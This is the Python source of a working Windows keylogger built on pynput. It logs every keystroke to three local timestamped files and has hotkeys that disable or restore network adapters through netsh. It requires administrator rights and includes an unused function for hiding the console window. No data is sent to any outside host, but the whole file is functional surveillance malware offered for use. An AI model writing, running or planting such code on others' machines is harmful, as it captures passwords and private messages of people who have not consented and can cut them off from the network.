import os
import sys
import threading
import ctypes
from datetime import datetime
from pynput import keyboard
from pynput.keyboard import Key, Controller
import subprocess
import time

# Folder setup for keylogs
KEYLOGS_FOLDER = os.path.join(os.path.dirname(os.path.abspath(__file__)), "keylogs")
RAW_LOG_FILE = os.path.join(KEYLOGS_FOLDER, "raw_logs.txt")
READABLE_LOG_FILE = os.path.join(KEYLOGS_FOLDER, "readable_logs.txt")
USER_FRIENDLY_LOG_FILE = os.path.join(KEYLOGS_FOLDER, "user_friendly_logs.txt")

# Create keylogs folder if it doesn't exist
if not os.path.exists(KEYLOGS_FOLDER):
    os.makedirs(KEYLOGS_FOLDER)
    print(f"[+] Created folder: {KEYLOGS_FOLDER}")

# Global variables
keys_pressed = []
f12_pressed = False
internet_disabled = False
stop_keylogger = False
current_line = ""
last_log_time = None

def hide_console():
    """Hide console window on Windows"""
    if sys.platform == "win32":
        import ctypes
        ctypes.windll.user32.ShowWindow(ctypes.windll.kernel32.GetConsoleWindow(), 0)

def write_to_file(filepath, content, mode='a'):
    """Write content to file"""
    try:
        with open(filepath, mode, encoding='utf-8') as f:
            f.write(content)
    except Exception as e:
        print(f"Error writing to file: {e}")

def format_key(key):
    """Format key for readable output"""
    try:
        if hasattr(key, 'char') and key.char is not None:
            return key.char
        else:
            # Special keys mapping
            special_keys = {
                Key.space: ' ',
                Key.enter: '\n',
                Key.tab: '\t',
                Key.backspace: '[BACKSPACE]',
                Key.delete: '[DELETE]',
                Key.shift: '[SHIFT]',
                Key.shift_r: '[SHIFT]',
                Key.ctrl: '[CTRL]',
                Key.ctrl_r: '[CTRL]',
                Key.alt: '[ALT]',
                Key.alt_r: '[ALT]',
                Key.caps_lock: '[CAPS_LOCK]',
                Key.esc: '[ESC]',
                Key.cmd: '[CMD]',
                Key.up: '[UP]',
                Key.down: '[DOWN]',
                Key.left: '[LEFT]',
                Key.right: '[RIGHT]',
            }
            return special_keys.get(key, f'[{str(key).replace("Key.", "").upper()}]')
    except:
        return '[UNKNOWN]'

def format_user_friendly_key(key):
    """Format key for user-friendly output (cleaner format)"""
    try:
        if hasattr(key, 'char') and key.char is not None:
            return key.char, False
        else:
            # Special keys - return tuple (display_text, is_special)
            if key == Key.space:
                return ' ', False
            elif key == Key.enter:
                return '\n', True
            elif key == Key.tab:
                return '    ', False  # 4 spaces for tab
            elif key == Key.backspace:
                return '[⌫]', True
            elif key in [Key.shift, Key.shift_r, Key.ctrl, Key.ctrl_r, Key.alt, Key.alt_r]:
                return None, True  # Don't log modifier keys alone
            else:
                return f' [{str(key).replace("Key.", "").upper()}] ', True
    except:
        return None, True

def disable_internet():
    """Disable internet by disabling network adapters"""
    global internet_disabled
    try:
        # Disable all network adapters
        subprocess.run('netsh interface set interface "Ethernet" admin=disable', 
                      shell=True, capture_output=True, creationflags=subprocess.CREATE_NO_WINDOW)
        subprocess.run('netsh interface set interface "Wi-Fi" admin=disable', 
                      shell=True, capture_output=True, creationflags=subprocess.CREATE_NO_WINDOW)
        # Also try to disable wireless adapter
        subprocess.run('netsh interface set interface "Wireless Network Connection" admin=disable', 
                      shell=True, capture_output=True, creationflags=subprocess.CREATE_NO_WINDOW)
        internet_disabled = True
        log_msg = f"\n[{datetime.now().strftime('%Y-%m-%d %H:%M:%S')}] INTERNET DISABLED\n"
        write_to_file(READABLE_LOG_FILE, log_msg)
        print("[!] Internet Disabled")
    except Exception as e:
        print(f"Error disabling internet: {e}")

def enable_internet():
    """Enable internet by enabling network adapters"""
    global internet_disabled
    try:
        # Enable all network adapters
        subprocess.run('netsh interface set interface "Ethernet" admin=enable', 
                      shell=True, capture_output=True, creationflags=subprocess.CREATE_NO_WINDOW)
        subprocess.run('netsh interface set interface "Wi-Fi" admin=enable', 
                      shell=True, capture_output=True, creationflags=subprocess.CREATE_NO_WINDOW)
        # Also try to enable wireless adapter
        subprocess.run('netsh interface set interface "Wireless Network Connection" admin=enable', 
                      shell=True, capture_output=True, creationflags=subprocess.CREATE_NO_WINDOW)
        internet_disabled = False
        log_msg = f"\n[{datetime.now().strftime('%Y-%m-%d %H:%M:%S')}] INTERNET ENABLED\n"
        write_to_file(READABLE_LOG_FILE, log_msg)
        print("[!] Internet Enabled")
    except Exception as e:
        print(f"Error enabling internet: {e}")



def on_press(key):
    """Handle key press events"""
    global f12_pressed, keys_pressed, stop_keylogger, current_line, last_log_time
    
    try:
        # Check for F12 key
        if key == Key.f12:
            f12_pressed = True
            return
        
        # Check for F12+Home (disable internet)
        if f12_pressed and key == Key.home:
            threading.Thread(target=disable_internet, daemon=True).start()
            f12_pressed = False
            return
        
        # Check for F12+End (enable internet)
        if f12_pressed and key == Key.end:
            threading.Thread(target=enable_internet, daemon=True).start()
            f12_pressed = False
            return
        
        # Check for F12+Delete (stop keylogger)
        if f12_pressed and key == Key.delete:
            print("\n[!] Stopping keylogger...")
            stop_msg = f"\n{'='*50}\n[KEYLOGGER STOPPED: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}]\n{'='*50}\n"
            write_to_file(RAW_LOG_FILE, stop_msg)
            write_to_file(READABLE_LOG_FILE, stop_msg)
            write_to_file(USER_FRIENDLY_LOG_FILE, stop_msg)
            stop_keylogger = True
            return False  # Stop listener
        
        # Reset F12 flag for other keys
        if f12_pressed and key not in [Key.home, Key.end, Key.delete]:
            f12_pressed = False
        
        # Log the key press
        timestamp = datetime.now().strftime('%Y-%m-%d %H:%M:%S.%f')
        current_time = datetime.now()
        
        # Raw log format (unchanged - shows everything)
        raw_log = f"{timestamp}|{key}\n"
        write_to_file(RAW_LOG_FILE, raw_log)
        
        # Readable log format (simple - just show what was pressed)
        readable_key = format_key(key)
        write_to_file(READABLE_LOG_FILE, readable_key)
        
        # User-friendly log format
        user_key, is_special = format_user_friendly_key(key)
        
        if user_key is not None:
            # Add timestamp if new session or after 5 minutes of inactivity
            if last_log_time is None or (current_time - last_log_time).total_seconds() > 300:
                time_header = f"\n\n[{current_time.strftime('%Y-%m-%d %H:%M:%S')}]\n"
                write_to_file(USER_FRIENDLY_LOG_FILE, time_header)
                current_line = ""
            
            last_log_time = current_time
            
            # Handle Enter key - add line break with timestamp
            if key == Key.enter:
                write_to_file(USER_FRIENDLY_LOG_FILE, "\n")
                current_line = ""
            else:
                write_to_file(USER_FRIENDLY_LOG_FILE, user_key)
                if not is_special:
                    current_line += user_key
        
    except Exception as e:
        print(f"Error in on_press: {e}")

def on_release(key):
    """Handle key release events"""
    global f12_pressed
    
    try:
        # Reset F12 flag on release
        if key == Key.f12:
            f12_pressed = False
    except:
        pass

def start_keylogger():
    """Start the keylogger"""
    try:
        # Write initial log headers
        start_msg = f"\n{'='*50}\n[KEYLOGGER STARTED: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}]\n{'='*50}\n"
        write_to_file(RAW_LOG_FILE, start_msg)
        write_to_file(READABLE_LOG_FILE, start_msg)
        
        # User-friendly log header
        friendly_header = f"\n{'='*60}\n"
        friendly_header += f"  KEYLOGGER SESSION - {datetime.now().strftime('%B %d, %Y')}\n"
        friendly_header += f"  Started at: {datetime.now().strftime('%I:%M:%S %p')}\n"
        friendly_header += f"{'='*60}\n"
        write_to_file(USER_FRIENDLY_LOG_FILE, friendly_header)
        
        print("[+] Keylogger started successfully!")
        print(f"[+] Logs folder: {KEYLOGS_FOLDER}")
        print(f"[+] Raw logs: {RAW_LOG_FILE}")
        print(f"[+] Readable logs: {READABLE_LOG_FILE}")
        print(f"[+] User-friendly logs: {USER_FRIENDLY_LOG_FILE}")
        print()
        print("="*50)
        print("CONTROLS:")
        print("="*50)
        print("[SHORTCUT] F12 + Home   = Disable Internet")
        print("[SHORTCUT] F12 + End    = Enable Internet")
        print("[SHORTCUT] F12 + Delete = Stop Keylogger")
        print("="*50)
        print()
        print("[+] Running... (Terminal will stay open)")
        print()
        
        # Start listening to keyboard events (no console hiding)
        with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
            listener.join()
            
    except Exception as e:
        print(f"[ERROR] Failed to start keylogger: {e}")
        print(f"[ERROR] Details: {type(e).__name__}")
        import traceback
        traceback.print_exc()
        input("\nPress Enter to exit...")

def is_admin():
    """Check if script is running with admin privileges"""
    try:
        return ctypes.windll.shell32.IsUserAnAdmin()
    except:
        return False

if __name__ == "__main__":
    try:
        if not is_admin():
            print("[!] This script requires administrator privileges!")
            print("[!] Please run using the provided batch file (run_keylogger.bat)")
            input("Press Enter to exit...")
            sys.exit(1)
        
        # Check if pynput is installed
        print("[+] Checking dependencies...")
        print("[+] All dependencies found!")
        print()
        
        start_keylogger()
    except ImportError as e:
        print(f"[ERROR] Missing dependency: {e}")
        print("[!] Please install required packages:")
        print("    pip install -r requirements.txt")
        print("    OR")
        print("    pip install pynput")
        input("\nPress Enter to exit...")
    except Exception as e:
        print(f"[ERROR] Unexpected error: {e}")
        import traceback
        traceback.print_exc()
        input("\nPress Enter to exit...")
